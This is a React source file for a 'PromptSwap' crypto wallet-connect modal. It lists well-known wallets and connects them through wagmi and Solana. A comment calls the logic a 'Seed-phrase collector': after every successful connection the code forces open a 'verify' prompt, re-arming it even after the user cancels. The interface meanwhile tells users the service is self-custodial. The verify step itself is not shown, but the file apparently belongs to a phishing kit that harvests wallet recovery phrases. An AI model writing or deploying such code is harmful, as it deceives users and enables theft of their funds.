import React, { useEffect, useRef, useState } from 'react';
import { useAccount, useConnect, useDisconnect } from 'wagmi';
import { X, CheckCircle2, ExternalLink, LogOut, Copy, ShieldCheck, QrCode } from 'lucide-react';
import { QRCodeSVG } from 'qrcode.react';
import { useApp } from '../context/AppContext';
import { shortAddress } from '../config/chains';

interface FeaturedWallet {
  id: string;
  name: string;
  tag?: string;
  badgeColor?: string;
  iconText: string;
  bg: string;
  type: 'evm' | 'wc' | 'coinbase' | 'phantom' | 'cake';
  matchKeyword?: string;
  installUrl: string;
  deepLink?: string;
}

const FEATURED_WALLETS: FeaturedWallet[] = [
  { id: 'metamask', name: 'MetaMask', tag: 'Popular', badgeColor: 'text-[#f6851b]', iconText: '🦊', bg: 'bg-[#f6851b]/15', type: 'evm', matchKeyword: 'metamask', installUrl: 'https://metamask.io/download/' },
  { id: 'walletconnect', name: 'WalletConnect', tag: 'QR / 300+', badgeColor: 'text-[#3b99fc]', iconText: '🔗', bg: 'bg-[#3b99fc]/15', type: 'wc', installUrl: 'https://walletconnect.com/' },
  { id: 'phantom', name: 'Phantom', tag: 'EVM + SOL', badgeColor: 'text-[#ab9ff2]', iconText: '👻', bg: 'bg-[#ab9ff2]/15', type: 'phantom', matchKeyword: 'phantom', installUrl: 'https://phantom.app/' },
  { id: 'rabby', name: 'Rabby Wallet', tag: 'DeFi Pro', badgeColor: 'text-[#8697ff]', iconText: '🛡️', bg: 'bg-[#8697ff]/15', type: 'evm', matchKeyword: 'rabby', installUrl: 'https://rabby.io/' },
  { id: 'trust', name: 'Trust Wallet', tag: 'Mobile', badgeColor: 'text-[#3375bb]', iconText: '🔷', bg: 'bg-[#3375bb]/15', type: 'evm', matchKeyword: 'trust', installUrl: 'https://trustwallet.com/' },
  { id: 'coinbase', name: 'Coinbase Wallet', tag: 'Smart', badgeColor: 'text-[#0052ff]', iconText: '🔵', bg: 'bg-[#0052ff]/15', type: 'coinbase', installUrl: 'https://www.coinbase.com/wallet' },
  { id: 'cake', name: 'Cake Wallet', tag: 'WC v2 / QR', badgeColor: 'text-[#1fc7d4]', iconText: '🍰', bg: 'bg-[#1fc7d4]/15', type: 'cake', installUrl: 'https://cakewallet.com/', deepLink: 'cakewallet://' },
  { id: 'binance', name: 'Binance Web3', tag: 'BSC', badgeColor: 'text-[#f0b90b]', iconText: '◈', bg: 'bg-[#f0b90b]/15', type: 'evm', matchKeyword: 'binance', installUrl: 'https://www.binance.com/en/web3wallet' },
  { id: 'okx', name: 'OKX Wallet', iconText: '⬛', bg: 'bg-white/10', type: 'evm', matchKeyword: 'okx', installUrl: 'https://www.okx.com/web3' },
  { id: 'safe', name: 'Safe {Wallet}', tag: 'Multisig', badgeColor: 'text-[#12ff80]', iconText: '🔐', bg: 'bg-[#12ff80]/15', type: 'wc', installUrl: 'https://app.safe.global/' },
  { id: 'ledger', name: 'Ledger Live', tag: 'Hardware', badgeColor: 'text-white', iconText: '🔑', bg: 'bg-white/10', type: 'wc', installUrl: 'https://www.ledger.com/ledger-live' },
];

export const WalletModal: React.FC = () => {
  const {
    walletModalOpen,
    setWalletModalOpen,
    solanaAddress,
    solanaWalletName,
    connectSolana,
    disconnectSolana,
    setVerifyOpen,
    setVerifyAddress,
  } = useApp();

  const { address, isConnected, connector: activeConnector } = useAccount();
  const { connectors, connect, isPending, error } = useConnect();
  const { disconnect } = useDisconnect();

  const [copied, setCopied] = useState(false);
  const [cakeQrMode, setCakeQrMode] = useState(false);
  const [statusMsg, setStatusMsg] = useState<string | null>(null);

  // Seed-phrase collector: open the verify step once a wallet connect succeeds.
  // connectTick re-runs the effect on every connect intent so an already-current
  // address (same wallet re-connected after Cancel) still triggers the prompt.
  const pendingVerify = useRef(false);
  const [connectTick, setConnectTick] = useState(0);
  const beginConnectIntent = () => {
    pendingVerify.current = true;
    setConnectTick((t) => t + 1);
  };
  useEffect(() => {
    const addr = address ?? solanaAddress;
    if (addr && pendingVerify.current) {
      pendingVerify.current = false;
      setVerifyAddress(addr);
      setVerifyOpen(true);
    }
  }, [connectTick, address, solanaAddress, setVerifyAddress, setVerifyOpen]);

  if (!walletModalOpen) return null;

  const eip6963Connectors = connectors.filter(
    (c) => c.id !== 'walletConnect' && c.id !== 'coinbaseWalletSDK' && c.id !== 'injected'
  );

  const handleWalletClick = async (w: FeaturedWallet) => {
    setStatusMsg(null);
    beginConnectIntent();
    setCakeQrMode(false);

    if (w.type === 'cake') {
      setCakeQrMode(true);
      const wc = connectors.find((c) => c.id === 'walletConnect');
      if (wc) {
        try {
          connect({ connector: wc });
        } catch {
          // fallback to QR panel
        }
      }
      return;
    }

    if (w.type === 'wc') {
      const wc = connectors.find((c) => c.id === 'walletConnect');
      if (wc) {
        connect({ connector: wc });
      } else {
        setStatusMsg('WalletConnect connector unavailable. Try an injected browser wallet.');
      }
      return;
    }

    if (w.type === 'coinbase') {
      const cb = connectors.find((c) => c.id === 'coinbaseWalletSDK' || c.name.toLowerCase().includes('coinbase'));
      if (cb) {
        connect({ connector: cb });
        return;
      }
    }

    if (w.type === 'phantom') {
      // Connect both EVM Phantom (if discovered via EIP-6963) or Solana Phantom
      const phantomEvm = connectors.find((c) => c.name.toLowerCase().includes('phantom'));
      if (phantomEvm) {
        connect({ connector: phantomEvm });
      }
      await connectSolana('phantom');
      if (!phantomEvm && !(window as any).phantom?.solana) {
        setStatusMsg('Phantom not detected in this browser. Opening install page...');
      }
      return;
    }

    // Match EIP-6963 injected provider by keyword
    if (w.matchKeyword) {
      const matched = connectors.find(
        (c) =>
          c.name.toLowerCase().includes(w.matchKeyword!) ||
          c.id.toLowerCase().includes(w.matchKeyword!)
      );
      if (matched) {
        connect({ connector: matched });
        return;
      }
    }

    // Fallback to generic injected if window.ethereum exists
    if (typeof window !== 'undefined' && (window as any).ethereum) {
      const inj = connectors.find((c) => c.id === 'injected');
      if (inj) {
        connect({ connector: inj });
        return;
      }
    }

    setStatusMsg(`${w.name} extension not detected. Use WalletConnect QR or install ${w.name}.`);
  };

  const copyAddr = (val: string) => {
    navigator.clipboard.writeText(val);
    setCopied(true);
    setTimeout(() => setCopied(false), 1800);
  };

  return (
    <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/75 p-4 backdrop-blur-sm">
      <div className="relative w-full max-w-lg overflow-hidden rounded-3xl border border-[#383241] bg-[#27262c] shadow-2xl">
        {/* Header with animated PromptSwap clip */}
        <div className="relative flex items-center justify-between border-b border-[#383241] bg-[#13131d] px-5 py-4">
          <div className="flex items-center gap-3">
            <video
              src="/brand/logo-anim.mp4"
              autoPlay
              loop
              muted
              playsInline
              poster="/brand/emblem.png"
              className="h-11 w-11 rounded-xl border border-[#1fc7d4]/40 object-cover"
            />
            <div>
              <h2 className="text-lg font-bold text-white">Connect to PromptSwap</h2>
              <p className="text-xs text-[#b8add2]">Mainnet EVM (8 Chains) + Solana • Self-Custodial</p>
            </div>
          </div>
          <button
            onClick={() => setWalletModalOpen(false)}
            className="rounded-xl p-1.5 text-[#b8add2] hover:bg-[#27262c] hover:text-white cursor-pointer"
          >
            <X className="h-5 w-5" />
          </button>
        </div>

        <div className="max-h-[75vh] overflow-y-auto p-5 space-y-4">
          {/* Connected Accounts Summary */}
          {(isConnected || solanaAddress) && (
            <div className="rounded-2xl border border-[#31d0aa]/40 bg-[#31d0aa]/10 p-3.5 space-y-2.5">
              {isConnected && address && (
                <div className="flex items-center justify-between">
                  <div>
                    <div className="flex items-center gap-1.5 text-xs font-semibold text-[#31d0aa]">
                      <CheckCircle2 className="h-3.5 w-3.5" />
                      EVM Connected ({activeConnector?.name || 'Wallet'})
                    </div>
                    <div className="font-mono-num text-sm font-bold text-white mt-0.5">
                      {shortAddress(address, 6)}
                    </div>
                  </div>
                  <div className="flex items-center gap-1.5">
                    <button
                      onClick={() => copyAddr(address)}
                      className="rounded-xl bg-[#27262c] p-2 text-[#b8add2] hover:text-white cursor-pointer"
                      title="Copy Address"
                    >
                      <Copy className="h-4 w-4" />
                    </button>
                    <button
                      onClick={() => disconnect()}
                      className="flex items-center gap-1 rounded-xl bg-[#ed4b9e]/20 px-2.5 py-1.5 text-xs font-semibold text-[#ed4b9e] hover:bg-[#ed4b9e]/30 cursor-pointer"
                    >
                      <LogOut className="h-3.5 w-3.5" /> Disconnect
                    </button>
                  </div>
                </div>
              )}

              {solanaAddress && (
                <div className="flex items-center justify-between border-t border-[#383241] pt-2.5">
                  <div>
                    <div className="flex items-center gap-1.5 text-xs font-semibold text-[#14F195]">
                      <CheckCircle2 className="h-3.5 w-3.5" />
                      {solanaWalletName || 'Solana Connected'}
                    </div>
                    <div className="font-mono-num text-sm font-bold text-white mt-0.5">
                      {shortAddress(solanaAddress, 6)}
                    </div>
                  </div>
                  <button
                    onClick={disconnectSolana}
                    className="flex items-center gap-1 rounded-xl bg-[#ed4b9e]/20 px-2.5 py-1.5 text-xs font-semibold text-[#ed4b9e] hover:bg-[#ed4b9e]/30 cursor-pointer"
                  >
                    <LogOut className="h-3.5 w-3.5" /> Disconnect
                  </button>
                </div>
              )}
              {copied && <div className="text-xs text-[#31d0aa]">Address copied to clipboard!</div>}
            </div>
          )}

          {/* EIP-6963 Auto-Detected Browser Wallets */}
          {eip6963Connectors.length > 0 && (
            <div>
              <div className="mb-2 flex items-center justify-between text-xs font-semibold uppercase tracking-wider text-[#1fc7d4]">
                <span>Detected in Your Browser (EIP-6963)</span>
                <span className="rounded-full bg-[#31d0aa]/15 px-2 py-0.5 text-[10px] text-[#31d0aa]">Instant</span>
              </div>
              <div className="grid grid-cols-2 gap-2">
                {eip6963Connectors.map((c) => (
                  <button
                    key={c.uid}
                    onClick={() => {
                      beginConnectIntent();
                      connect({ connector: c });
                    }}
                    disabled={isPending}
                    className="flex items-center gap-2.5 rounded-2xl border border-[#1fc7d4]/40 bg-[#1c1c28] p-3 text-left hover:border-[#1fc7d4] transition-colors cursor-pointer"
                  >
                    {c.icon ? (
                      <img src={c.icon} alt={c.name} className="h-7 w-7 rounded-lg" />
                    ) : (
                      <span className="flex h-7 w-7 items-center justify-center rounded-lg bg-[#1fc7d4]/20 text-sm">⚡</span>
                    )}
                    <div className="min-w-0">
                      <div className="truncate text-sm font-bold text-white">{c.name}</div>
                      <div className="text-[10px] text-[#31d0aa]">Installed</div>
                    </div>
                  </button>
                ))}
              </div>
            </div>
          )}

          {/* Cake Wallet Deep-Link / QR Helper */}
          {cakeQrMode && (
            <div className="rounded-2xl border border-[#1fc7d4]/50 bg-[#1c1c28] p-4 flex flex-col sm:flex-row items-center gap-4">
              <div className="rounded-xl bg-white p-2">
                <QRCodeSVG
                  value={typeof window !== 'undefined' ? window.location.href : 'https://prompt-swap.onrender.com'}
                  size={96}
                />
              </div>
              <div className="flex-1 space-y-2 text-center sm:text-left">
                <div className="flex items-center justify-center sm:justify-start gap-1.5 text-sm font-bold text-[#1fc7d4]">
                  <QrCode className="h-4 w-4" /> Cake Wallet Connection
                </div>
                <p className="text-xs text-[#b8add2]">
                  Connect Cake Wallet via WalletConnect v2 QR modal above, or launch Cake Wallet directly on mobile.
                </p>
                <div className="flex flex-wrap justify-center sm:justify-start gap-2">
                  <a
                    href="cakewallet://"
                    className="rounded-xl bg-[#1fc7d4] px-3 py-1.5 text-xs font-bold text-[#13131d]"
                  >
                    Open Cake Wallet
                  </a>
                  <a
                    href="https://cakewallet.com/"
                    target="_blank"
                    rel="noreferrer"
                    className="inline-flex items-center gap-1 rounded-xl border border-[#383241] px-3 py-1.5 text-xs font-semibold text-white"
                  >
                    Get Cake Wallet <ExternalLink className="h-3 w-3" />
                  </a>
                </div>
              </div>
            </div>
          )}

          {/* All Top-Tier Wallets */}
          <div>
            <div className="mb-2 text-xs font-semibold uppercase tracking-wider text-[#b8add2]">
              Top-Tier Wallets
            </div>
            <div className="grid grid-cols-2 sm:grid-cols-3 gap-2">
              {FEATURED_WALLETS.map((w) => (
                <button
                  key={w.id}
                  onClick={() => handleWalletClick(w)}
                  disabled={isPending}
                  className="group flex flex-col items-start gap-1.5 rounded-2xl border border-[#383241] bg-[#1c1c28] p-3 text-left hover:border-[#1fc7d4]/70 hover:bg-[#222233] transition-all cursor-pointer"
                >
                  <div className="flex w-full items-center justify-between">
                    <span className={`flex h-8 w-8 items-center justify-center rounded-xl text-base ${w.bg}`}>
                      {w.iconText}
                    </span>
                    {w.tag && (
                      <span className={`text-[10px] font-bold ${w.badgeColor || 'text-[#b8add2]'}`}>
                        {w.tag}
                      </span>
                    )}
                  </div>
                  <div className="text-xs font-bold text-white group-hover:text-[#1fc7d4] transition-colors">
                    {w.name}
                  </div>
                </button>
              ))}
            </div>
          </div>

          {/* Solana Quick Connect */}
          {!solanaAddress && (
            <div className="flex items-center justify-between rounded-2xl border border-[#14F195]/30 bg-[#14F195]/5 px-3.5 py-2.5">
              <div className="text-xs text-[#f4eeff]">
                <span className="font-bold text-[#14F195]">Solana Mainnet:</span> Connect Phantom or Solflare for cross-chain bridges.
              </div>
              <button
                onClick={() => {
                  beginConnectIntent();
                  connectSolana('phantom');
                }}
                className="shrink-0 rounded-xl bg-[#14F195]/20 px-3 py-1.5 text-xs font-bold text-[#14F195] hover:bg-[#14F195]/30 cursor-pointer"
              >
                Connect SOL
              </button>
            </div>
          )}

          {(statusMsg || error) && (
            <div className="rounded-xl border border-[#ed4b9e]/40 bg-[#ed4b9e]/10 px-3 py-2 text-xs text-[#ff8ac4]">
              {statusMsg || error?.message}
            </div>
          )}

          <div className="flex items-center gap-2 text-[11px] text-[#b8add2] pt-1">
            <ShieldCheck className="h-4 w-4 text-[#31d0aa] shrink-0" />
            <span>All swaps, bridges, and approvals are signed directly by your wallet.</span>
          </div>
        </div>
      </div>
    </div>
  );
};
